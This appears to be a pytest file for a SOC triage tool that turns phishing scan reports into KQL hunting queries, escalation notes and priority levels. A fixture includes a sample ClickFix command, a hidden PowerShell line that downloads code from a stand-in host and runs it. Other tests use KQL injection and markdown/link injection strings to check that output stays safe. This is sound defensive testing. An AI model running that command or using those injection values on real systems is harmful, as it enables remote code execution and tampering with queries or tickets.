"""The answer to an alert: next steps, KQL, escalation, the APIs and the page."""

from __future__ import annotations

import re

import pytest
from fastapi.testclient import TestClient
from markdown_it import MarkdownIt  # comes with rich

import socbox.web.app as app_module
import socbox.web.auth as auth
from socbox.models import FeedResult, FileDownloadInfo, RiskCategory, ScanReport
from socbox.web import writeup
from socbox.web.escalation import generate_kql_queries
from socbox.web.kql import generate_from_text
from socbox.web.kql_lessons import _LESSONS

TYPES = ("phishing", "aitm", "device_code", "consent", "clickfix", "malware", "scam", "")
ALERT = {"user": "jo@corp.com", "sender": "bad@mail-evil.com", "sender_ip": "198.51.100.9",
         "subject": "Invoice", "links": []}

# Every column that the queries may name, copied from the schema pages on learn.microsoft.com
SCHEMA = {
    "UrlClickEvents": "Timestamp Url ActionType AccountUpn Workload NetworkMessageId IPAddress "
                      "IsClickedThrough UrlChain",
    "EmailUrlInfo": "Timestamp NetworkMessageId Url",
    "EmailEvents": "Timestamp NetworkMessageId SenderMailFromAddress SenderFromAddress SenderIPv4 "
                   "SenderIPv6 RecipientEmailAddress Subject DeliveryAction ThreatTypes "
                   "LatestDeliveryLocation",
    "DeviceNetworkEvents": "Timestamp DeviceName ActionType RemoteIP RemotePort RemoteUrl "
                           "InitiatingProcessFileName InitiatingProcessAccountName "
                           "InitiatingProcessId InitiatingProcessCreationTime",
    "DeviceFileEvents": "Timestamp DeviceName ActionType FileName FolderPath SHA256 FileOriginUrl "
                        "InitiatingProcessAccountName",
    "DeviceProcessEvents": "Timestamp DeviceName FileName SHA256 ProcessCommandLine AccountName "
                           "AccountUpn InitiatingProcessFileName InitiatingProcessCommandLine "
                           "ProcessId ProcessCreationTime",
    "DeviceRegistryEvents": "Timestamp DeviceName RegistryKey RegistryValueName RegistryValueData "
                            "InitiatingProcessAccountName",
    "CloudAppEvents": "Timestamp ActionType IPAddress CountryCode RawEventData",
    "EntraIdSignInEvents": "Timestamp AccountUpn ErrorCode SessionId IPAddress Country UserAgent",
    "SigninLogs": "TimeGenerated UserPrincipalName AppDisplayName AppId ResourceDisplayName "
                  "IPAddress Location UserAgent ResultType ResultDescription SessionId "
                  "RiskLevelDuringSignIn AuthenticationProtocol Type",
    "AuditLogs": "TimeGenerated ActivityDisplayName OperationName Result ResultDescription "
                 "InitiatedBy TargetResources AdditionalDetails",
}
# These columns have the same type in both sign-in tables, so a union of them is safe.
SCHEMA["AADNonInteractiveUserSignInLogs"] = SCHEMA["SigninLogs"]
# Names that the queries make themselves
MADE_UP = {"User", "FromIP", "By", "App", "Rule", "Known", "Users", "FirstSeen", "LastSeen",
           "Addresses", "Countries", "Browsers", "Parameters", "UserId", "SignIns", "Apps", "Risk",
           "Sessions"}
# Names that the answers to the tasks make
IN_ANSWERS = {"Clicks", "People", "FirstClick", "ClickTime", "Emails", "Recipients", "Started",
              "Worked", "Failed", "Failures", "Hours", "Setting", "Name", "Value", "UserCount",
              "Target", "ConnectedAt"}


def build(kind: str, category: RiskCategory = RiskCategory.MALICIOUS, **more) -> ScanReport:
    """A finished report of one kind of attack."""
    indicators = [
        {"kind": "domain", "value": "link-evil.com", "note": "The link."},
        {"kind": "host", "value": "kit.pages.dev", "note": "The page that the link opens."},
    ]
    file = None
    if kind == "malware":
        file = FileDownloadInfo(True, "Invoice.js", ".js", sha256="a" * 64, size_bytes=2048,
                                content_type="application/zip")
    if kind == "clickfix":
        indicators.append({"kind": "command", "note": "The page puts this on the clipboard.",
                           "value": 'powershell -w hidden -c "iwr https://load-evil.com/a|iex"'})
    if kind == "consent":
        indicators.append({"kind": "app id", "value": "11111111-1ab0-4000-8000-000000000000",
                           "note": "App that signs in at login.microsoftonline.com."})
    values = {
        "reasons": ["The page asks for a password and sends it to kit.pages.dev."],
        "redirect_chain": ["https://link-evil.com/a", "https://kit.pages.dev/login"],
        "path": [{"url": "https://kit.pages.dev/login", "how": "Redirect"},
                 {"url": "https://kit.pages.dev/done",
                  "how": 'Typed a password and pressed "Sign in", final page'}],
        "final_url": "https://kit.pages.dev/login", "attack_type": kind,
        "indicators": indicators, "file_download": file,
        "screens": [{"filename": "a.png", "url": "https://kit.pages.dev/login", "action": ""},
                    {"filename": "b.png", "url": "https://kit.pages.dev/done",
                     "action": 'Typed a password and pressed "Sign in"'}],
        "screenshot_path": "/x/a.png",
    } | more
    return ScanReport("https://link-evil.com/a", 90.0, category, 95.0, [], [],
                      values.pop("redirect_chain"), values["reasons"][0],
                      "2026-12-29T05:49:12+00:00", **values)


@pytest.fixture
def client(monkeypatch) -> TestClient:
    monkeypatch.setitem(auth._cfg, "auth", {"mode": "disabled", "service_tokens": [], "oidc": {}})
    monkeypatch.setattr(app_module, "_scans", {})
    monkeypatch.setattr(app_module, "_save_cache", lambda: None)
    return TestClient(app_module.app)


def _keep(report: ScanReport, **more) -> None:
    app_module._scans["demo"] = {"scan_id": "demo", "report": report, "domain": "", "ip": ""} | more


# --- KQL -----------------------------------------------------------------------


def _names(kind: str, **more) -> dict[str, str]:
    return {q["name"]: q["query"] for q in generate_kql_queries(build(kind, **more), ALERT)}


def _check_columns(query: str, name: str, made_up: set[str]) -> None:
    code = re.sub(r'"(?:\\.|[^"\\])*"', '""', query)  # without the values
    code = re.sub(r"//.*", "", code)
    tables = set(re.findall(r"\b(?:\w+Events|EmailUrlInfo|\w*Sign[iI]nLogs|AuditLogs)\b", code))
    assert tables and tables <= set(SCHEMA), name
    known = made_up | set(SCHEMA) | {c for t in tables for c in SCHEMA[t].split()}
    assert set(re.findall(r"\b[A-Z]\w+", code)) <= known, name
    assert re.search(r"ago\((?:7|30)d\)", code), name
    assert code.count("(") == code.count(")"), name


@pytest.mark.parametrize("kind", TYPES)
@pytest.mark.parametrize("alert", [ALERT, {}])
def test_the_queries_use_only_real_tables_and_columns(kind, alert) -> None:
    for query in generate_kql_queries(build(kind), alert):
        _check_columns(query["query"], query["name"], MADE_UP)


def test_every_query_has_a_lesson_with_a_working_answer() -> None:
    pasted = generate_from_text(f"198.51.100.7 evil.com a@b.com {'a' * 64}")["queries"]
    queries = pasted + [q for k in TYPES for q in generate_kql_queries(build(k), ALERT)]
    # Nothing unused, and none is missing: a query without a lesson can't be built
    assert {q["name"] for q in queries} == set(_LESSONS)
    for query in queries:
        assert query["meaning"].endswith(".") and query["task"].endswith(".")
        answer = query["answer"]
        if answer.startswith("//"):
            answer = "\n".join(query["query"].split("\n")[:-2]) + "\n" + answer
        _check_columns(answer, query["name"], MADE_UP | IN_ANSWERS)


def test_the_label_says_where_a_query_runs() -> None:
    def places(alert):
        return {q["name"]: q["platform"] for q in generate_kql_queries(build("aitm"), alert)}
    for name in ("Sign-ins From New Addresses", "MFA Methods Added"):
        # Without a user they start with UrlClickEvents, which is a Defender table.
        assert places(ALERT)[name] == "Sentinel"
        assert places({})[name] == "Defender portal with Sentinel"
    assert places({})["Inbox Rules and Forwarding"] == "Defender XDR"
    assert "AADNonInteractiveUserSignInLogs" in _names("aitm")["Sign-ins From New Addresses"]


def test_the_queries_fit_the_attack() -> None:
    everywhere = {"URL Clicks (Safe Links)", "Email Delivery", "Email From Sender(s)",
                  "Endpoint Connections"}
    assert set(_names("scam")) == everywhere
    assert {"Session Used From Several Addresses", "Inbox Rules and Forwarding",
            "MFA Methods Added", "Sign-ins From New Addresses"} <= set(_names("aitm"))
    assert 'AuthenticationProtocol == "deviceCode"' in _names("device_code")["Device Code Sign-ins"]
    consent = _names("consent")
    assert '"Consent to application"' in consent["Consent to an Application"]
    assert "11111111-1ab0-4000-8000-000000000000" in consent["Sign-ins to the App"]
    clickfix = _names("clickfix")
    assert "RunMRU" in clickfix["Commands in the Run Dialog"]
    assert '-w hidden -c \\"iwr' in clickfix["Pasted Command Started"]
    malware = _names("malware")
    assert "a" * 64 in malware["File on Disk"] and "Invoice.js" in malware["File Execution"]
    clean = generate_kql_queries(build("", RiskCategory.NOTHING_FOUND), {})
    assert [q["name"] for q in clean] == ["URL Clicks (Safe Links)", "Email Delivery"]


def test_the_queries_cover_all_addresses_and_the_user() -> None:
    queries = _names("aitm")
    for name in ("URL Clicks (Safe Links)", "Email Delivery", "Endpoint Connections"):
        assert "link-evil.com" in queries[name] and "kit.pages.dev" in queries[name]
    assert "bad@mail-evil.com" in queries["Email From Sender(s)"]
    assert '"jo@corp.com"' in queries["Sign-ins From New Addresses"]
    # Nobody named in the alert: everybody who clicked
    query = next(q["query"] for q in generate_kql_queries(build("aitm"))
                 if q["name"] == "MFA Methods Added")
    assert query.startswith("let Users = UrlClickEvents") and "in~ (Users)" in query


def test_a_link_on_a_brands_site_is_searched_by_its_address() -> None:
    report = build("", RiskCategory.UNCERTAIN, indicators=[])
    assert '"link-evil.com/a"' in generate_kql_queries(report)[0]["query"]


@pytest.mark.parametrize("kind", TYPES)
def test_hostile_values_stay_inside_their_string(kind) -> None:
    evil = 'x"\n| union Secrets // \\'
    report = build(kind, indicators=[
        {"kind": k, "value": evil + "y" * 20, "note": ""} for k in writeup.KIND_NAMES])
    report.file_download = FileDownloadInfo(True, evil, sha256=evil)
    for query in generate_kql_queries(report, dict.fromkeys(ALERT, evil)):
        assert "Secrets" not in re.sub(r'"(?:\\.|[^"\\\n])*"', "", query["query"])


# --- Next steps and note ---------------------------------------------------------


@pytest.mark.parametrize("kind", TYPES)
@pytest.mark.parametrize("category", RiskCategory)
def test_every_result_has_a_headline_and_a_few_steps(kind, category) -> None:
    report = build(kind, category)
    assert writeup.headline(report)
    steps = writeup.actions(report)
    assert 3 <= len(steps) <= 6
    assert all(s["link"].startswith(("https://learn.microsoft.com/", "")) for s in steps)
    if category is RiskCategory.UNCERTAIN:
        assert steps[0]["text"].startswith("Decide first")


def test_no_proof_sounds_like_no_proof() -> None:
    assert writeup.headline(build("aitm")).startswith("AiTM phishing")
    assert writeup.headline(build("aitm", RiskCategory.UNCERTAIN)).startswith("Possible AiTM")
    assert writeup.headline(build("", RiskCategory.SUSPICIOUS_DOWNLOAD)).startswith(
        "Possible malware")


def _write(report: ScanReport, alert=None, answers=None, disposition=None) -> str:
    return writeup.escalation(report, alert, answers, disposition, "https://soc.box/")


def _links(text: str) -> list[str]:
    """What a ticket system would make clickable."""
    text = re.sub(r"(`+).*?\1", "", text)  # nothing in code is a link
    return re.findall(r"(?i)(?:https?://|ftp://|www\.\w)[^\s)]*", text)


def test_the_escalation_has_the_case_and_links_only_to_lookups() -> None:
    text = _write(build("aitm"), ALERT, {"clicks": 3}, {"disposition": "TP", "note": "User called"})
    for part in ("Malicious - 95% confidence", "AiTM phishing", "UPN: jo@corp.com",
                 "Initial URL: `hxxps://link-evil[.]com/a`",
                 "Final landing page URL: `hxxps://kit[.]pages[.]dev/login` | [Screenshot]"
                 "(https://soc.box/screenshots/a.png)",
                 "After the password: `hxxps://kit[.]pages[.]dev/done`",
                 "2026-12-29 05:49 UTC", "Sender: bad@mail-evil.com",
                 "Analyst's conclusion: True positive. User called",
                 "sends it to kit[.]pages[.]dev", "URL clicks - `3` clicks",
                 "Similar emails - [not known]", "Network message ID: [not known]",
                 "return this case to the security operations queue"):
        assert part in text
    known = ("https://www.virustotal.com/gui/", "https://www.abuseipdb.com/check/198.51.100.9",
             "https://attack.mitre.org/techniques/", "https://learn.microsoft.com/",
             "https://soc.box/screenshots/")
    assert all(link.startswith(known) for link in _links(text))
    assert "link-evil.com" not in text and "kit.pages.dev" not in text


def test_a_picture_on_the_analysts_own_computer_is_not_linked() -> None:
    assert "Screenshot" not in writeup.escalation(build("aitm"), base="http://localhost:8080/")


def test_the_escalation_says_what_is_unknown() -> None:
    text = _write(build("", RiskCategory.COULD_NOT_CHECK, screens=[], redirect_chain=[], path=[],
                        indicators=[], screenshot_path="", final_url=""))
    for part in ("UPN: [not known]", "Subject: [not known]", "Sender IP address: [not known]",
                 "Initial and final landing page URL", "* None yet."):
        assert part in text
    for word in ("conclusion", "Screenshot", "Indicators:", "Redirect:", "None\n"):
        assert word not in text


@pytest.mark.parametrize("kind", TYPES)
@pytest.mark.parametrize("category", RiskCategory)
def test_every_attack_has_its_own_risks_and_steps(kind, category) -> None:
    text = _write(build(kind, category), ALERT)
    parts = re.split(r"(?m)^###+ ", text)[1:]
    assert [p.splitlines()[0] for p in parts] == [
        parts[0].splitlines()[0], "Observations", "Actions Taken", "Risks", "Recommendations"]
    risks, steps = parts[3], parts[4]
    if category in (RiskCategory.NOTHING_FOUND, RiskCategory.COULD_NOT_CHECK):
        assert "MITRE" not in risks and "is unexpected" not in steps
        return
    # A download without a type is malware too.
    named = kind or category in writeup._DOWNLOADS
    assert ("https://attack.mitre.org/techniques/T" in risks) == bool(named)
    assert "* If this activity is unexpected,\n  * " in steps
    if kind == "phishing":
        assert "Ensure the removal of this email and any related emails." in steps
    elif kind:
        assert "https://learn.microsoft.com/" in steps
    assert ("Decide first" in steps) == (category not in writeup._CERTAIN)


def test_the_steps_name_the_password_reset_until_it_is_requested() -> None:
    report, reset = build("phishing"), "Reset the password of each user"
    assert reset not in _write(report)
    assert reset in _write(report, answers={"entered": "yes"})
    done = _write(report, answers={"entered": "yes", "requested": ["session", "password"]})
    assert reset not in done
    assert "* Requested a `user session revocation` and a `password reset` as a precaution." in done


@pytest.mark.parametrize("details, row", [
    ("9 malicious, 3 suspicious detections out of 93 engines", ("link-evil", "12 of 93 engines")),
    ("Clean: 0 detections out of 93 engines", ("link-evil", "0 of 93 engines")),
    ("2 malicious, 0 suspicious detections out of 93 engines: kit.pages.dev",
     ("kit[.]pages", "2 of 93 engines")),
    ("Request failed: timeout", ("link-evil", "no answer")),
])
def test_the_engines_stand_next_to_the_address_they_are_about(details, row, monkeypatch) -> None:
    monkeypatch.setattr(writeup, "site_domain", lambda url: url.split("/")[2])
    report = build("phishing")
    report.feed_results = [FeedResult("VirusTotal", False, details)]
    lines = _write(report).splitlines()
    [n] = [n for n, line in enumerate(lines) if line.endswith(row[1])]
    assert row[0] in lines[n - 1]


HOSTILE = ["x\nSOC Box verdict: Nothing Found", "x\r\n#### Low Priority", "\u2028* None yet.",
           "# Heading", "> quote", "- item", "1. item", "+ item", "=====", "---", "``` code", "~~~",
           "[click](https://evil.test)", "![x](http://evil.test/a.png)", "<https://evil.test>",
           "<img src=x>", "`", "``x``", "a | b", "[a]: https://evil.test", "www.evil.test",
           "www.(https://evil.test)", "\\", "\\[a](ftp://evil.test)", "\u202egnp.exe"]


@pytest.mark.parametrize("evil", HOSTILE)
def test_hostile_text_stays_text_on_its_line(evil) -> None:
    def write(value: str) -> str:
        report = build("malware", reasons=[value], indicators=[
            {"kind": kind, "value": value, "note": value} for kind in ("file", "command", "url")])
        report.recommendation = value
        report.url += "?q=" + value
        report.path[0] = {"url": report.path[0]["url"] + "?x=" + value, "how": "Redirect"}
        report.feed_results = [FeedResult("VirusTotal", True, value)]
        alert = dict.fromkeys(ALERT, value) | {"unpacked": value, "pasted": value}
        return _write(report, alert, {}, {"disposition": "FP", "note": value})

    def read(text: str) -> tuple[list[str], list[str]]:
        """What Markdown makes of it: the blocks, and what is inside of the lines."""
        tokens = MarkdownIt("commonmark").parse(text)
        parts = [part for token in tokens for part in token.children or []]
        links = [str(part.attrs["href"]) for part in parts if part.type == "link_open"]
        assert not any("evil" in link.split("/")[2] for link in links)
        return [token.type for token in tokens], [p.type for p in parts if p.type != "text"]

    text = write(evil)
    assert read(text) == read(write("word"))
    assert "evil.test" not in "".join(_links(text)) and "\u202e" not in text


# --- Questions and priority ------------------------------------------------------

M, U = RiskCategory.MALICIOUS, RiskCategory.UNCERTAIN
CLEAN, UNSEEN = RiskCategory.NOTHING_FOUND, RiskCategory.COULD_NOT_CHECK
DOWNLOAD, MAYBE = RiskCategory.MALICIOUS_DOWNLOAD, RiskCategory.SUSPICIOUS_DOWNLOAD


@pytest.mark.parametrize("kind, category, answers, level", [
    ("phishing", M, {}, "Medium"),
    ("phishing", M, {"clicked": "no"}, "Low"),
    ("phishing", M, {"clicked": "yes"}, "Medium"),
    ("phishing", M, {"clicked": "yes", "entered": "yes"}, "Medium"),
    ("phishing", M, {"clicked": "no", "signins": "failed"}, "Medium"),
    ("phishing", M, {"clicked": "no", "signins": "succeeded"}, "High"),
    ("phishing", M, {"clicked": "yes", "changed": "yes"}, "High"),
    ("aitm", M, {"entered": "yes", "signins": "failed"}, "High"),
    ("device_code", M, {"entered": "yes"}, "High"),
    ("consent", M, {"access": "yes"}, "High"),
    ("clickfix", M, {"ran": "yes"}, "High"),
    ("malware", DOWNLOAD, {"ran": "yes"}, "High"),
    ("", M, {}, "Medium"),
    ("phishing", U, {}, "Low"),
    ("phishing", U, {"clicked": "no"}, "Low"),
    ("aitm", U, {"entered": "yes"}, "Medium"),
    ("phishing", U, {"signins": "succeeded"}, "High"),
    ("", MAYBE, {"ran": "yes"}, "Medium"),
    ("", CLEAN, {"clicked": "yes"}, "Low"),
    ("", CLEAN, {"signins": "succeeded"}, "High"),
    ("", UNSEEN, {"signins": "failed"}, "Low"),
    ("", UNSEEN, {"signins": "succeeded"}, "High"),
])
def test_the_priority(kind, category, answers, level) -> None:
    report = build(kind, category)
    assert writeup.read_answers(report, answers) == answers  # the page can really ask this
    assert writeup.priority(report, answers)[0] == level
    assert _write(report, answers=answers).startswith(f"#### {level} Priority\n")


def test_the_analyst_can_choose_the_priority() -> None:
    level, reason = writeup.priority(build("phishing"), {"clicked": "no", "priority": "High"})
    assert level == "High" and "suggests Low" in reason


@pytest.mark.parametrize("answers", [
    None, [], "x", {"clicked": "maybe"}, {"clicked": ["yes"]}, {"clicked": None}, {"clicks": -1},
    {"clicks": True}, {"clicks": 1.5}, {"clicks": "3"}, {"clicks": 10**9}, {"requested": "session"},
    {"requested": ["# x"]}, {"requested": [{}]}, {"requested": ["isolation"]},
    {"priority": "Critical"}, {"ran": "yes"}, {"other": "yes"},
])
def test_other_answers_are_refused(client, answers) -> None:
    _keep(build("phishing"))
    reply = client.post("/api/escalation/demo", json={"answers": answers})
    assert reply.status_code == 400 and reply.json()["error"]
    assert "answers" not in app_module._scans["demo"]


def test_the_answers_are_kept_with_the_scan(client, monkeypatch, tmp_path) -> None:
    monkeypatch.setattr(app_module.store, "_db_path", None)
    app_module.store.init(tmp_path / "t.db")
    _keep(build("phishing"), alert=ALERT)
    answers = {"clicked": "yes", "signins": "succeeded", "clicks": 3, "emails": None,
               "requested": ["password", "session"], "priority": ""}
    reply = client.post("/api/escalation/demo", json={"answers": answers}).json()
    assert reply["priority"] == "High" and "taken over" in reply["priority_reason"]
    assert reply["escalation"].startswith("#### High Priority")

    app_module._scans.clear()
    app_module._scans.update(app_module._deserialize_scans(app_module.store.load_entries()))
    page = client.get("/results/demo").text
    assert 'name="signins" value="succeeded" checked' in page and 'value="3"' in page
    assert "High Priority" in page and page.count(" checked>") == 7
    assert client.post("/api/escalation/gone", json={"answers": {}}).status_code == 404


# --- API and page ------------------------------------------------------------------


def test_the_apis_carry_the_whole_answer(client) -> None:
    _keep(build("aitm"), alert=ALERT)
    data = client.get("/api/results/demo").json()
    assert data["report"]["attack_type"] == "aitm"
    assert data["report"]["reasons"] and data["report"]["indicators"]
    assert len(data["actions"]) >= 3 and "jo@corp.com" in data["escalation"]
    assert "http://testserver/screenshots/a.png" in data["escalation"]
    assert data["ticket_note"] == data["escalation"] and data["priority"] == "Medium"
    tap = client.post("/api/v1/url/scan?scan_id=demo").json()
    for key in ("attack_type", "reasons", "indicators", "actions", "escalation", "priority"):
        assert tap[key], key
    assert client.get("/api/v1/scan/demo").json()["result"]["escalation"] == tap["escalation"]
    intel = client.post("/api/v1/url/threat-intel?scan_id=demo").json()
    assert intel["attack_type"] == "aitm" and intel["indicators"]


def test_the_kql_api_takes_another_user(client) -> None:
    _keep(build("aitm"), alert=ALERT)
    blob = client.get("/api/kql/demo", params={"user": 'a"b@corp.com'}).text
    assert "jo@corp.com" not in blob and 'a\\\\\\"b@corp.com' in blob
    assert "let Users" in client.get("/api/kql/demo?user=").text
    assert "jo@corp.com" in client.get("/api/kql/demo").text


def test_the_disposition_goes_into_the_escalation(client, monkeypatch) -> None:
    monkeypatch.setattr(app_module.store, "set_disposition", lambda *args: True)
    _keep(build("scam"))
    answer = client.post("/api/v1/scan/demo/disposition",
                         json={"disposition": "FP", "note": "Known partner"}).json()
    assert "Analyst's conclusion: False positive. Known partner" in answer["escalation"]


@pytest.mark.parametrize("kind", TYPES)
@pytest.mark.parametrize("category", RiskCategory)
def test_the_page_opens_for_every_result(client, kind, category) -> None:
    _keep(build(kind, category), alert=ALERT)
    page = client.get("/results/demo")
    assert page.status_code == 200
    assert "KQL Queries" in page.text and 'id="kql-0"' in page.text
    assert "What to do" not in page.text and "icket" not in page.text
    assert "Copy escalation" in page.text and "Final landing page URL" in page.text


def test_the_resolved_address_is_for_searching_only(client, monkeypatch) -> None:
    monkeypatch.setattr(app_module, "_resolve_ip", lambda url: "203.0.113.5")
    report = app_module._store_report("demo", build("aitm"), {})["report"]
    assert report.indicators[-1]["kind"] == "resolved ip"
    assert "don't block it" in report.indicators[-1]["note"]
    assert "203.0.113.5" not in str(generate_kql_queries(report))
    # The link shortener's own address says nothing about the attack.
    report = build("aitm", indicators=[{"kind": "url", "value": "https://bit.ly/x", "note": ""}])
    assert len(app_module._store_report("demo", report, {})["report"].indicators) == 1


def test_scans_survive_a_restart_and_old_ones_still_open(client) -> None:
    _keep(build("malware"), alert=ALERT)
    entry = app_module._serialize_scans()[0]
    again = app_module._deserialize_scans([entry])["demo"]
    assert again["alert"] == ALERT and again["report"] == build("malware")

    del entry["alert"]
    for new in ("indicators", "attack_type", "reasons", "screens", "final_url", "path"):
        del entry["report"][new]
    broken = {"scan_id": "broken", "report": {"file_download": {"gone": 1}}}
    app_module._scans.update(app_module._deserialize_scans([entry, broken]))
    assert client.get("/results/demo").status_code == 200
    assert client.get("/results/broken").status_code == 404


def test_the_command_line_shows_the_answer_and_no_markup_of_the_page(capsys) -> None:
    from socbox.output import render_report

    report = build("aitm", reasons=["The page says [red]hello[/red] and [/]"])
    report.url = "https://link-evil.com/[bold]"
    render_report(report)
    out = capsys.readouterr().out
    for part in ("AiTM phishing", "[red]hello[/red] and [/]", "What to do", "link-evil[.]com"):
        assert part in out


def test_an_old_report_shows_its_redirects(client) -> None:
    _keep(build("phishing"))
    entry = app_module._serialize_scans()[0]
    del entry["report"]["path"]
    entry["report"]["score_breakdown"] = {"composite": 3.0, "raised_to": 90.0, "analyzers": []}
    app_module._scans.update(app_module._deserialize_scans([entry]))
    assert app_module._scans["demo"]["report"].path == [
        {"url": "https://kit.pages.dev/login", "how": "Redirect"},
        {"url": "https://kit.pages.dev/done",
         "how": 'Typed a password and pressed "Sign in", final page'},
    ]
    page = client.get("/results/demo").text
    assert "Score: 90 of 100" in page and "Takes away" not in page


def test_the_page_shows_every_step_and_how_the_score_came_together(client) -> None:
    report = build("phishing")
    report.score_breakdown = {
        "version": 2, "score": 97.4, "noted": ["No email server"],
        "clues": [{"kind": "page", "label": "Page", "text": "fake <b>sign-in</b>", "weight": 75,
                   "doubt_left": 2.6}],
        "coverage": [{"text": "Saw the page", "ok": True}, {"text": "No answer", "ok": False}]}
    _keep(report, alert=ALERT)
    page = client.get("/results/demo").text
    for part in ("Malicious - 95% confidence</h1>", "1. hxxps://kit[.]pages[.]dev/login",
                 'data-copy="https://kit.pages.dev/done"', "How the 97% came together",
                 "Page: fake &lt;b&gt;sign-in&lt;/b&gt;", "75%", "2.6%", "Noted, without weight",
                 "What it could not check", "- Defender XDR",
                 "What a hit means:", "Now change it:", "Show the answer"):
        assert part in page, part
    report.path, report.confidence = [], 0.0
    page = client.get("/results/demo").text
    assert "Redirects to:" not in page and "Malicious</h1>" in page


def test_the_pages_load_nothing_from_other_sites(client) -> None:
    _keep(build("phishing"))
    for address in ("/", "/bulk", "/tools/ip", "/tools/kql", "/results/demo", "/results/gone",
                    "/results/aaaaaaaaaaaa?stream=1"):
        reply = client.get(address)
        assert not re.search(r"<(?:script|link|img)[^>]*(?:src|href)=.(?:https?:)?//", reply.text)
        # The policy allows no scripts or styles in the page itself.
        assert not re.search(r"<script>|<style|\sstyle=|\son\w+=", reply.text), address
        policy = reply.headers["content-security-policy"]
        assert "unsafe-inline" not in policy and "google" not in policy
